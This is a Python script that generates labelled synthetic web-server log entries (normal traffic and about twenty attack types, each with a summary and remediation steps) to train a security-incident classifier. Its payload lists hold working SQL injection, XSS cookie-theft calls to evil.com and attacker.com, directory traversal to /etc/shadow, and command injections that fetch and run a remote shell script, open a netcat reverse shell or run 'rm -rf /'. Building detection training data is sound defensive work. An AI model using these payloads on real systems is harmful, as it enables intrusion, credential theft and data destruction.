
#Generates diverse HTTP access log entries for ML training.
#Combines with existing dataset to produce a larger, more varied training set.


import json
import random
import hashlib
from datetime import datetime, timedelta
from pathlib import Path

random.seed(42)

#helpers 

def rand_ip(private=False):
    if private:
        return f"192.168.{random.randint(0,255)}.{random.randint(1,254)}"
    pools = [
        lambda: f"185.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        lambda: f"198.51.100.{random.randint(1,254)}",
        lambda: f"203.0.{random.randint(100,200)}.{random.randint(1,254)}",
        lambda: f"{random.randint(45,220)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        lambda: f"91.{random.randint(100,250)}.{random.randint(1,200)}.{random.randint(1,254)}",
        lambda: f"176.{random.randint(50,200)}.{random.randint(1,254)}.{random.randint(1,254)}",
        lambda: f"5.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        lambda: f"77.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
    ]
    return random.choice(pools)()

def rand_ts():
    base = datetime(2024, 1, 1) + timedelta(days=random.randint(0, 500))
    base += timedelta(hours=random.randint(0,23), minutes=random.randint(0,59), seconds=random.randint(0,59))
    return base.strftime("%d/%b/%Y:%H:%M:%S +0000")

def rand_size(lo=100, hi=8000):
    return random.randint(lo, hi)

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (Android 13; Mobile; rv:109.0) Gecko/121.0 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko",
]

SCANNERS = [
    "sqlmap/1.7.8#stable (https://sqlmap.org)",
    "sqlmap/1.6.12 (https://sqlmap.org)",
    "Nikto/2.1.6",
    "Nmap Scripting Engine",
    "masscan/1.3",
    "ZAP/2.14.0",
    "Burp Suite",
    "python-requests/2.31.0",
    "Go-http-client/1.1",
    "curl/7.88.1",
    "Hydra",
    "dirbuster/1.0-RC1",
    "gobuster/3.6",
    "wfuzz/3.1.0",
    "nuclei/2.9.15",
]

REFERRERS = ["-", "https://www.google.com/", "https://example.com/", "-", "-", "-"]

def ua(attack=False):
    return random.choice(SCANNERS if attack else BROWSERS)

def ref():
    return random.choice(REFERRERS)

def log_line(ip, method, path, status, size=None, agent=None, referrer=None):
    if size is None:
        size = rand_size()
    if agent is None:
        agent = ua()
    if referrer is None:
        referrer = ref()
    ts = rand_ts()
    return f'{ip} - - [{ts}] "{method} {path} HTTP/1.1" {status} {size} "{referrer}" "{agent}"'

def entry(log, incident_type, risk_level, summary, remediation):
    return {"log": log, "incident_type": incident_type, "risk_level": risk_level,
            "summary": summary, "remediation": remediation}

# SAFE / NORMAL traffic
NORMAL_PATHS = [
    "/", "/home", "/about", "/contact", "/index.html", "/products", "/services",
    "/blog", "/api/status", "/api/health", "/api/v1/users", "/api/v1/products",
    "/dashboard", "/profile", "/settings", "/help", "/faq", "/pricing",
    "/news", "/events", "/gallery", "/portfolio", "/team", "/careers",
    "/static/js/app.js", "/static/css/styles.css", "/favicon.ico", "/robots.txt",
    "/sitemap.xml", "/api/v2/items", "/api/v2/orders", "/api/v2/auth/refresh",
    "/media/logo.png", "/fonts/roboto.woff2",
]

SAFE_POST_PATHS = [
    "/api/v1/login", "/api/v1/logout", "/api/v2/submit", "/contact",
    "/api/v1/register", "/api/v2/feedback", "/api/v1/reset-password",
    "/api/v2/orders", "/api/v2/payments", "/api/v1/profile/update",
]

def gen_normal(n=700):
    records = []
    for _ in range(n):
        ip = rand_ip()
        method = random.choices(["GET", "POST", "PUT", "DELETE", "HEAD", "OPTIONS"],
                                weights=[60, 20, 8, 5, 4, 3])[0]
        path = random.choice(NORMAL_PATHS if method == "GET" else SAFE_POST_PATHS + NORMAL_PATHS)
        status = random.choices([200, 201, 204, 301, 302, 304],
                                weights=[55, 8, 5, 10, 10, 12])[0]
        size = rand_size(200, 12000)
        summary = f"Legitimate {method} request to {path} from {ip}, returned HTTP {status}."
        records.append(entry(
            log_line(ip, method, path, status, size),
            "normal", "Low", summary,
            ["No action needed."]
        ))
    return records


def gen_normal_404(n=120):
    records = []
    missing_paths = [
        "/old-page", "/en/about", "/wp-login.php", "/images/banner.jpg",
        "/css/old.css", "/api/v0/data", "/legacy/app", "/2023/news",
        "/themes/default/img/logo.png", "/js/jquery-1.9.js", "/page-not-here",
        "/eng/mozilla/handbook/", "/docs/api", "/archive/2020/",
    ]
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(missing_paths) + f"/{random.randint(1,999)}"
        records.append(entry(
            log_line(ip, "GET", path, 404, rand_size(100, 800)),
            "normal_404", "Low",
            f"Standard 404 response for missing resource {path}. No threat indicators.",
            ["Verify the resource path is correct.", "Update broken links if applicable."]
        ))
    return records


# ATTACK traffic
# 1. Brute force login
def gen_brute_force(n=90):
    records = []
    endpoints = ["/login", "/admin/login", "/wp-login.php", "/api/auth", "/signin",
                 "/api/v1/login", "/user/login", "/account/login", "/portal/login"]
    for _ in range(n):
        ip = rand_ip()
        ep = random.choice(endpoints)
        status = random.choices([401, 403, 200], weights=[70, 20, 10])[0]
        variant = random.randint(1, 4)
        if variant == 1:
            summary = f"Failed login attempt to {ep} from {ip}. Indicates brute-force password guessing."
        elif variant == 2:
            summary = f"Repeated authentication failure at {ep} from single IP {ip}. Automated credential stuffing likely."
        elif variant == 3:
            summary = f"Multiple consecutive 401 responses from {ip} to {ep}. Classic brute-force signature."
        else:
            summary = f"High-frequency POST to {ep} with failed authentication from {ip}. Possible password spray attack."
        records.append(entry(
            log_line(ip, "POST", ep, status, rand_size(100, 400), ua(True)),
            "brute_force_login", "High", summary,
            ["Enable account lockout after N failures.",
             "Apply rate limiting to the login endpoint.",
             "Block or throttle IP if behaviour persists.",
             "Enable CAPTCHA or MFA."]
        ))
    return records


# 2. SQL injection
SQL_PAYLOADS = [
    "/product.php?id=1%20OR%201=1",
    "/search?q=1'+OR+'1'='1",
    "/user?id=1;DROP TABLE users--",
    "/item?id=1 UNION SELECT null,username,password FROM users--",
    "/page?id=1%27%20OR%20%271%27%3D%271",
    "/api/items?filter=1 OR 1=1",
    "/login?user=admin'--&pass=x",
    "/product?cat=1 AND SLEEP(5)--",
    "/search?q=' UNION SELECT table_name,null FROM information_schema.tables--",
    "/api/v1/data?id=1%3BSELECT%20*%20FROM%20users",
    "/report?from=2020&to=2023' OR '1'='1",
    "/item?sku=ABC'; INSERT INTO logs VALUES('pwned')--",
    "/users?role=admin' OR 1=1--",
    "/api/query?val=1 AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
    "/search?term=test%27%20AND%20SLEEP(5)--",
]

def gen_sqli(n=90):
    records = []
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(SQL_PAYLOADS)
        status = random.choices([200, 500, 400, 403], weights=[40, 30, 20, 10])[0]
        technique = random.choice(["UNION-based", "Boolean-based blind", "Time-based blind", "Error-based", "stacked queries"])
        summary = f"{technique} SQL injection attempt from {ip} targeting {payload.split('?')[0]}. Malicious SQL in query parameter."
        records.append(entry(
            log_line(ip, "GET", payload, status, rand_size(200, 2000), ua(True)),
            "sql_injection_attempt", "High", summary,
            ["Sanitise and parameterise all database queries.",
             "Deploy WAF rules blocking SQL keywords in parameters.",
             "Review affected endpoint for vulnerabilities.",
             "Check database logs for any successful injection."]
        ))
    return records


# 3. XSS
XSS_PAYLOADS = [
    "/search?q=<script>alert('xss')</script>",
    "/comment?text=<img src=x onerror=alert(1)>",
    "/search?q=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E",
    "/profile?name=<svg onload=alert('XSS')>",
    "/page?title=<iframe src=javascript:alert('xss')>",
    "/api/search?q=<body onload=alert(1)>",
    "/feedback?msg=javascript:alert('XSS')",
    "/view?id=<script>fetch('https://evil.com?c='+document.cookie)</script>",
    "/search?q=%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "/api/v1/notes?content=<div onmouseover=alert(1)>hover me</div>",
    "/user?name=<script>document.location='http://attacker.com/'+document.cookie</script>",
    "/search?q=<ScRiPt>alert('XSS')</sCrIpT>",
]

def gen_xss(n=80):
    records = []
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(XSS_PAYLOADS)
        status = random.choices([200, 400, 403], weights=[50, 30, 20])[0]
        xss_type = random.choice(["Reflected XSS", "Stored XSS attempt", "DOM-based XSS", "XSS with cookie theft"])
        summary = f"{xss_type} from {ip}. Malicious script tag injected into request parameter."
        records.append(entry(
            log_line(ip, "GET", payload, status, rand_size(300, 3000), ua(True)),
            "xss_attempt", "High", summary,
            ["Encode all user-supplied output in HTML context.",
             "Implement Content Security Policy (CSP) headers.",
             "Sanitise input on both client and server side.",
             "Deploy WAF rules to block script injection patterns."]
        ))
    return records


# 4. Directory traversal
TRAVERSAL_PAYLOADS = [
    "/../../etc/passwd",
    "/../../../etc/shadow",
    "/download?file=../../etc/passwd",
    "/api/file?path=../../../../etc/hosts",
    "/view?doc=..%2F..%2F..%2Fetc%2Fpasswd",
    "/load?template=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "/images/../../../etc/passwd",
    "/api/get?name=....//....//etc/passwd",
    "/static/%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/api/read?path=..%252f..%252fetc%252fpasswd",  # double-encoded
    "/files?name=..%c0%af..%c0%afetc%c0%afpasswd",  # unicode encoded
    "/download?f=/etc/nginx/nginx.conf",
    "/api/log?file=/var/log/auth.log",
    "/resource?id=../../config/database.yml",
    "/template?name=../../../etc/crontab",
]

def gen_traversal(n=80):
    records = []
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(TRAVERSAL_PAYLOADS)
        status = random.choices([200, 400, 403, 404], weights=[20, 35, 30, 15])[0]
        technique = random.choice(["Path traversal", "Directory traversal", "Encoded path traversal", "Double-encoded traversal"])
        summary = f"{technique} attempt from {ip}. Trying to access files outside web root via relative path sequences."
        records.append(entry(
            log_line(ip, "GET", payload, status, rand_size(100, 1500), ua(True)),
            "directory_traversal", "High", summary,
            ["Validate and canonicalise all file path inputs.",
             "Restrict file access to the web root directory.",
             "Use chroot or container isolation.",
             "Block requests containing path traversal patterns."]
        ))
    return records


# 5. Command injection
CMD_PAYLOADS = [
    "/status?cmd=`whoami`",
    "/ping?host=127.0.0.1;cat /etc/passwd",
    "/api/exec?cmd=ls -la /etc",
    "/util?op=ping&target=8.8.8.8|id",
    "/status?cmd=`rm -rf /`",
    "/api/run?shell=wget http://evil.com/shell.sh -O /tmp/shell.sh && bash /tmp/shell.sh",
    "/network?host=$(cat /etc/shadow)",
    "/tool?input=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd",
    "/diag?target=localhost%0aid",
    "/check?host=8.8.8.8&&nc -e /bin/sh attacker.com 4444",
    "/api/health?probe=localhost;python3 -c 'import socket,subprocess;...'",
    "/service?name=nginx|curl http://169.254.169.254/latest/meta-data/",
]

def gen_cmdi(n=75):
    records = []
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(CMD_PAYLOADS)
        status = random.choices([200, 500, 403, 400], weights=[30, 35, 20, 15])[0]
        variant = random.choice(["OS command injection", "Command chaining", "Blind command injection", "Shell injection"])
        summary = f"{variant} attempt from {ip}. Shell metacharacters detected in request parameter."
        records.append(entry(
            log_line(ip, "GET", payload, status, rand_size(100, 2000), ua(True)),
            "command_injection", "High", summary,
            ["Never pass user input to shell commands.",
             "Use parameterised APIs instead of shell execution.",
             "Block requests containing shell metacharacters.",
             "Apply principle of least privilege to the web process."]
        ))
    return records


# 6. SSRF
SSRF_PAYLOADS = [
    "/fetch?url=http://127.0.0.1:8080/admin",
    "/proxy?target=http://169.254.169.254/latest/meta-data/",
    "/api/webhook?callback=http://internal-service:3000/health",
    "/load?src=http://192.168.1.1/router-admin",
    "/image?url=http://localhost:5432/",
    "/api/fetch?endpoint=http://0.0.0.0:22/",
    "/redirect?to=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "/api/request?url=file:///etc/passwd",
    "/preview?page=http://[::1]/admin",
    "/api/proxy?url=http://metadata.google.internal/computeMetadata/v1/",
    "/share?link=http://10.0.0.1/internal-api",
    "/api/check?target=http://burpcollaborator.net/ssrf-test",
]

def gen_ssrf(n=75):
    records = []
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(SSRF_PAYLOADS)
        status = random.choices([200, 403, 500, 302], weights=[35, 30, 20, 15])[0]
        target = random.choice(["cloud metadata", "internal service", "localhost admin", "file system", "internal network"])
        summary = f"SSRF attempt from {ip} targeting {target}. Request crafted to make server issue request to internal resource."
        records.append(entry(
            log_line(ip, "GET", payload, status, rand_size(100, 1500), ua(True)),
            "ssrf_attempt", "High", summary,
            ["Whitelist allowed URL schemes and hosts.",
             "Block requests to private IP ranges (RFC1918, loopback, link-local).",
             "Use a firewall to prevent outbound connections from the web tier.",
             "Audit all URL-fetching functionality."]
        ))
    return records


# 7. Path / admin scanning
SCAN_PATHS = [
    "/wp-admin", "/wp-login.php", "/admin", "/administrator", "/phpmyadmin",
    "/.env", "/.git/config", "/config.php", "/backup.sql", "/db_backup.zip",
    "/admin/config", "/panel", "/cpanel", "/.htaccess", "/.htpasswd",
    "/api/admin", "/management", "/server-status", "/actuator/env",
    "/actuator/health", "/actuator/beans", "/.well-known/security.txt",
    "/debug", "/test", "/temp", "/old", "/backup", "/install.php",
    "/web.config", "/appsettings.json", "/.DS_Store", "/package.json",
    "/composer.json", "/Dockerfile", "/docker-compose.yml",
]

def gen_path_scan(n=90):
    records = []
    for _ in range(n):
        ip = rand_ip()
        # Same IP hits multiple paths (realistic scan behaviour)
        path = random.choice(SCAN_PATHS)
        status = random.choices([404, 403, 200, 301], weights=[55, 30, 10, 5])[0]
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(100, 600), ua(True)),
            "path_scanning", "High",
            f"Path scanning from {ip}. Probing for sensitive files and admin panels: {path}.",
            ["Block access to sensitive paths via web server config.",
             "Return consistent 404 responses to avoid fingerprinting.",
             "Rate-limit or block IPs hitting many non-existent paths.",
             "Remove or protect sensitive files from web root."]
        ))
    return records


# 8. Admin panel scanning
ADMIN_PATHS = [
    "/admin", "/admin/login", "/admin/dashboard", "/admin/users",
    "/admin/settings", "/admin/files", "/admin/reports", "/admin/config",
    "/manager/html", "/wp-admin/", "/wp-admin/admin.php", "/administrator/",
    "/backend", "/backend/login", "/control", "/controlpanel",
    "/adminpanel", "/siteadmin", "/admin1", "/admin2",
]

def gen_admin_scan(n=70):
    records = []
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(ADMIN_PATHS)
        status = random.choices([404, 403, 401, 302], weights=[50, 30, 15, 5])[0]
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(100, 500), ua(True)),
            "admin_panel_scanning", "High",
            f"Admin panel discovery attempt from {ip}. Probing {path} for administrative interfaces.",
            ["Restrict admin access by IP or VPN only.",
             "Use non-default admin path and obscure it.",
             "Enforce strong authentication on all admin interfaces.",
             "Monitor and alert on repeated admin path requests."]
        ))
    return records


# 9. Malicious file upload
UPLOAD_PAYLOADS = [
    ('/upload', 'filename=shell.php'),
    ('/api/upload', 'filename=backdoor.php5'),
    ('/files/upload', 'filename=payload.phtml'),
    ('/media/upload', 'filename=webshell.php%00.jpg'),
    ('/api/avatar', 'filename=cmd.php'),
    ('/upload/profile', 'filename=exploit.php3'),
    ('/api/documents', 'filename=evil.jsp'),
    ('/upload/resume', 'filename=malware.exe'),
    ('/api/media', 'filename=shell.asp'),
    ('/upload', 'filename=cmd.aspx'),
    ('/api/import', 'filename=payload.svg'),  # XSS via SVG
    ('/files', 'filename=shell.php;.jpg'),    # double extension bypass
]

def gen_file_upload(n=70):
    records = []
    for _ in range(n):
        ip = rand_ip()
        path, ref_header = random.choice(UPLOAD_PAYLOADS)
        ext = ref_header.split("=")[1] if "=" in ref_header else "unknown"
        status = random.choices([200, 403, 400, 413], weights=[30, 40, 20, 10])[0]
        records.append(entry(
            log_line(ip, "POST", path, status, rand_size(500, 50000), ua(True), ref_header),
            "malicious_file_upload", "High",
            f"Malicious file upload attempt from {ip}. Suspicious filename: {ref_header}. Possible web shell upload.",
            ["Whitelist allowed file extensions and MIME types.",
             "Store uploads outside the web root.",
             "Scan uploaded files with antivirus before serving.",
             "Rename uploaded files to remove executable extensions."]
        ))
    return records


# 10. High error rate / error burst
def gen_high_error_rate(n=70):
    records = []
    paths = ["/api/data", "/api/process", "/api/run", "/api/execute",
             "/service/call", "/api/v1/resource", "/backend/process"]
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(paths)
        status = random.choices([500, 502, 503, 504], weights=[55, 20, 15, 10])[0]
        count = random.randint(20, 80)
        summary = f"High server error rate: {count}+ {status} responses from {ip} to {path}. May indicate DoS, fuzzing, or backend instability under attack."
        records.append(entry(
            log_line(ip, random.choice(["GET", "POST"]), path, status, rand_size(100, 1024)),
            "high_error_rate", "Medium", summary,
            ["Investigate backend service health.",
             "Check for resource exhaustion or DoS.",
             "Apply rate limiting to affected endpoints.",
             "Review application logs for underlying errors."]
        ))
    return records


# 11. Malformed HTTP method
MALFORMED_METHODS = [
    "G3T", "GETT", "PPOST", "DELET", "PATCHING", "OPTS", "CONECT",
    "G€T", "P0ST", "GGETT", "GET/", "\\x47\\x45\\x54", "TRACE",
    "TRACK", "DEBUG", "PROPFIND", "PROPPATCH", "MOVE", "COPY", "LOCK",
]

def gen_malformed_method(n=60):
    records = []
    paths = ["/admin", "/api/data", "/", "/login", "/api/exec", "/admin/config"]
    for _ in range(n):
        ip = rand_ip()
        method = random.choice(MALFORMED_METHODS)
        path = random.choice(paths)
        status = random.choices([400, 405, 501], weights=[60, 30, 10])[0]
        summary = f"Malformed HTTP method '{method}' from {ip} to {path}. May indicate fuzzing, evasion attempt, or misconfigured client."
        records.append(entry(
            log_line(ip, method, path, status, rand_size(10, 200)),
            "malformed_http_method", "Medium", summary,
            ["Reject requests with unknown HTTP methods.",
             "Log and monitor for fuzzing patterns.",
             "Ensure WAF validates HTTP method whitelist."]
        ))
    return records


# 12. Suspicious bot / tool
BOT_AGENTS = [
    "curl/7.88.1", "curl/8.0.1", "Wget/1.21.4",
    "python-requests/2.31.0", "python-urllib3/2.0.3",
    "Go-http-client/1.1", "Go-http-client/2.0",
    "Java/17.0.9", "Java/11.0.21",
    "libwww-perl/6.75", "LWP::Simple",
    "axios/1.6.2", "node-fetch/3.3.2",
    "HTTPie/3.2.2", "Postman/10.21",
    "masscan/1.3", "ZmEu",
]

def gen_suspicious_bot(n=60):
    records = []
    paths = ["/", "/api/v1/users", "/admin", "/api/data", "/login",
             "/api/v2/items", "/wp-json/wp/v2/users", "/api/keys"]
    for _ in range(n):
        ip = rand_ip()
        agent = random.choice(BOT_AGENTS)
        path = random.choice(paths)
        status = random.choices([200, 403, 404, 429], weights=[50, 20, 20, 10])[0]
        summary = f"Automated tool access from {ip} using non-browser agent '{agent}'. May indicate scripted probing or API abuse."
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(200, 5000), agent),
            "suspicious_bot", "Medium", summary,
            ["Verify request origin with CAPTCHA or API key.",
             "Rate-limit non-browser clients.",
             "Monitor automated access patterns.",
             "Block known scanning tool user agents if not expected."]
        ))
    return records


# 13. Suspicious country / impossible travel
def gen_suspicious_country(n=60):
    records = []
    sensitive_paths = ["/login", "/admin/login", "/api/auth", "/api/admin",
                       "/api/v1/login", "/dashboard/login", "/portal"]
    risky_ips = [
        f"185.{random.randint(1,100)}.{random.randint(1,254)}.{random.randint(1,254)}",
        f"91.{random.randint(200,254)}.{random.randint(1,254)}.{random.randint(1,254)}",
        f"45.{random.randint(140,200)}.{random.randint(1,254)}.{random.randint(1,254)}",
    ]
    for _ in range(n):
        ip = random.choice(risky_ips) if random.random() < 0.6 else rand_ip()
        path = random.choice(sensitive_paths)
        status = random.choices([200, 401, 403], weights=[40, 40, 20])[0]
        summary = f"Login or sensitive access from {ip} which geolocates to a high-risk jurisdiction. Possible account takeover or credential stuffing."
        records.append(entry(
            log_line(ip, "POST", path, status, rand_size(200, 600), ua(True)),
            "suspicious_country", "Medium", summary,
            ["Correlate with user account locations for impossible travel detection.",
             "Enforce MFA for logins from unusual regions.",
             "Alert security team for manual review.",
             "Consider geo-blocking high-risk IP ranges."]
        ))
    return records


# 14. CGI exploit attempts
CGI_PAYLOADS = [
    "/cgi-bin/test.cgi?exec=/bin/bash",
    "/cgi-bin/printenv.pl",
    "/cgi-bin/env.cgi",
    "/cgi-bin/bash?-c+id",
    "/cgi-bin/php?-r+system('id')",
    "/cgi-bin/test-cgi",
    "/cgi-bin/finger",
    "/cgi-bin/nph-test-cgi",
    "/cgi-bin/exploit.pl?cmd=id",
    "/cgi-bin/vuln.cgi?data=../../../../etc/passwd",
]

def gen_cgi_exploit(n=60):
    records = []
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(CGI_PAYLOADS)
        status = random.choices([200, 404, 500, 403], weights=[25, 35, 25, 15])[0]
        summary = f"CGI exploitation attempt from {ip}. Targeting legacy CGI script {payload.split('?')[0]} with malicious parameters."
        records.append(entry(
            log_line(ip, "GET", payload, status, rand_size(50, 2000), ua(True)),
            "cgi_exploit_attempt", "High", summary,
            ["Disable CGI if not required.",
             "Restrict CGI script execution to approved scripts only.",
             "Patch or remove vulnerable CGI scripts.",
             "Monitor CGI access logs for anomalous patterns."]
        ))
    return records


# 15. Malformed path errors
MALFORMED_PATHS = [
    "/images/./", "/css/../js/./", "/api/v1//users",
    "/.//etc/passwd", "/api/%00/exec", "/test/..;/admin",
    "/%2e%2e/etc/passwd", "/api/\x00exec", "/..;/WEB-INF/web.xml",
    "/%u002e%u002e/etc/passwd", "//admin//", "/api///v1///data",
]

def gen_malformed_path(n=55):
    records = []
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(MALFORMED_PATHS)
        status = random.choices([400, 500, 404], weights=[50, 30, 20])[0]
        summary = f"Malformed path request from {ip}: {path}. Path contains null bytes, double slashes, or encoded traversal sequences."
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(50, 500)),
            "malformed_path_error", "Medium", summary,
            ["Normalise and validate URL paths before processing.",
             "Block requests with path traversal or null byte sequences.",
             "Log malformed requests for pattern analysis."]
        ))
    return records


# 16. Binary fuzzing
def gen_binary_fuzzing(n=50):
    records = []
    payloads = [
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
        "%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41",
        "\\x41\\x41\\x41\\x41\\x41\\x41\\x41\\x41",
        "<BINARY_PAYLOAD>",
        "\\x00\\x00\\x00\\x00\\x00\\x00\\x00",
        "%00%00%00%00%00%00%00%00",
        "FUZZ_FUZZ_FUZZ_FUZZ_FUZZ",
        "CRASH_TEST_AAAA",
    ]
    for _ in range(n):
        ip = rand_ip()
        payload = random.choice(payloads)
        status = random.choices([400, 500, 200], weights=[60, 30, 10])[0]
        summary = f"Binary fuzzing or buffer overflow attempt from {ip}. Request contains non-printable or repeated bytes indicative of fuzzing tools."
        records.append(entry(
            f'{ip} - - [{rand_ts()}] "{payload}" {status} {rand_size(0, 200)} "-" "{ua(True)}"',
            "binary_fuzzing_attack", "High", summary,
            ["Ensure input length validation on all endpoints.",
             "Test application with fuzzing tools in a safe environment to find and patch weaknesses.",
             "Monitor for requests containing high entropy or non-ASCII data."]
        ))
    return records


# 17. CGI parameter scanning
CGI_SCAN_PATHS = [
    "/cgi-bin/counter.cgi?page=main&COUNT=0",
    "/cgi-bin/search.pl?query=test&maxresults=10",
    "/cgi-bin/stats.cgi?host=localhost",
    "/cgi-bin/formmail.pl?to=test@test.com",
    "/cgi-bin/guestbook.cgi?action=view",
    "/cgi-bin/banner.pl?id=1",
    "/cgi-bin/mailer.cgi?email=x@x.com",
]

def gen_cgi_param_scan(n=55):
    records = []
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(CGI_SCAN_PATHS)
        status = random.choices([404, 500, 200], weights=[50, 30, 20])[0]
        summary = f"CGI parameter scanning from {ip}. Probing CGI scripts with parameter variations to discover vulnerabilities."
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(50, 500)),
            "cgi_parameter_scanning", "Medium", summary,
            ["Disable unused CGI scripts.",
             "Monitor CGI parameter variations from single IPs.",
             "Apply input validation to all CGI parameters."]
        ))
    return records


# 18. Legacy CGI search probing
def gen_legacy_cgi(n=50):
    records = []
    paths = [
        "/cgi-bin/pursuit?query=test&first=1&maxhits=10",
        "/cgi-bin/websearch?q=security&start=0",
        "/cgi-bin/search?terms=admin&minscore=0.01",
        "/cgi-bin/htimage.exe?20,20",
        "/cgi-bin/imagemap/logo?100,50",
        "/cgi-bin/nph-proxy.cgi/http://example.com/",
    ]
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(paths)
        status = random.choices([404, 302, 200], weights=[60, 20, 20])[0]
        summary = f"Request to legacy CGI endpoint {path} from {ip}. Legacy scripts may contain exploitable vulnerabilities."
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(50, 500)),
            "legacy_cgi_search", "Low", summary,
            ["Remove or disable legacy CGI scripts.",
             "Redirect to current equivalents if needed.",
             "Monitor access to deprecated endpoints."]
        ))
    return records


# 19. CGI error attacks
def gen_cgi_error(n=55):
    records = []
    paths = [
        "/cgi-bin/geturlstats.pl",
        "/cgi-bin/broken.cgi",
        "/cgi-bin/error_handler.cgi?code=500",
        "/cgi-bin/debug.pl?verbose=1",
    ]
    for _ in range(n):
        ip = rand_ip()
        path = random.choice(paths)
        status = random.choices([500, 404], weights=[70, 30])[0]
        summary = f"Repeated server errors from CGI endpoint {path} triggered by {ip}. May indicate exploit attempts causing script crashes."
        records.append(entry(
            log_line(ip, "GET", path, status, rand_size(0, 200)),
            "cgi_error_attack", "Medium", summary,
            ["Disable or patch vulnerable CGI scripts.",
             "Monitor CGI error rates for spikes.",
             "Ensure CGI scripts handle errors gracefully."]
        ))
    return records


# assemble
def generate_all():
    all_records = []
    generators = [
        (gen_normal, 700),
        (gen_normal_404, 120),
        (gen_brute_force, 90),
        (gen_sqli, 90),
        (gen_xss, 80),
        (gen_traversal, 80),
        (gen_cmdi, 75),
        (gen_ssrf, 75),
        (gen_path_scan, 90),
        (gen_admin_scan, 70),
        (gen_file_upload, 70),
        (gen_high_error_rate, 70),
        (gen_malformed_method, 60),
        (gen_suspicious_bot, 60),
        (gen_suspicious_country, 60),
        (gen_cgi_exploit, 60),
        (gen_malformed_path, 55),
        (gen_binary_fuzzing, 50),
        (gen_cgi_param_scan, 55),
        (gen_legacy_cgi, 50),
        (gen_cgi_error, 55),
    ]
    for gen_fn, count in generators:
        batch = gen_fn(count)
        all_records.extend(batch)
        print(f"  {gen_fn.__name__:30s} → {len(batch):4d} records")

    random.shuffle(all_records)
    return all_records


if __name__ == "__main__":
    out_path = Path("data/request_logs_dataset_v2.jsonl")
    existing_path = Path("data/request_logs_dataset.jsonl")

    print("=== Generating new synthetic records ===")
    new_records = generate_all()
    print(f"\nNew synthetic records: {len(new_records)}")

    # Load and keep existing records
    existing = []
    if existing_path.exists():
        with open(existing_path) as f:
            for line in f:
                line = line.strip()
                if line:
                    existing.append(json.loads(line))
        print(f"Existing records:      {len(existing)}")

    combined = existing + new_records
    random.shuffle(combined)

    # Stats
    from collections import Counter
    risk_counts = Counter(r["risk_level"] for r in combined)
    type_counts = Counter(r["incident_type"] for r in combined)

    print(f"\nTotal combined:        {len(combined)}")
    print(f"Risk distribution:     {dict(risk_counts)}")
    print(f"\nIncident type counts:")
    for k, v in sorted(type_counts.items(), key=lambda x: -x[1]):
        print(f"  {k:35s} {v:4d}")

    with open(out_path, "w") as f:
        for r in combined:
            f.write(json.dumps(r) + "\n")

    print(f"\n✓ Written to {out_path}")
    print(f"\nTo use this dataset, rename it:")
    print(f"  cp data/request_logs_dataset.jsonl data/request_logs_dataset_v1_backup.jsonl")
    print(f"  mv data/request_logs_dataset_v2.jsonl data/request_logs_dataset.jsonl")
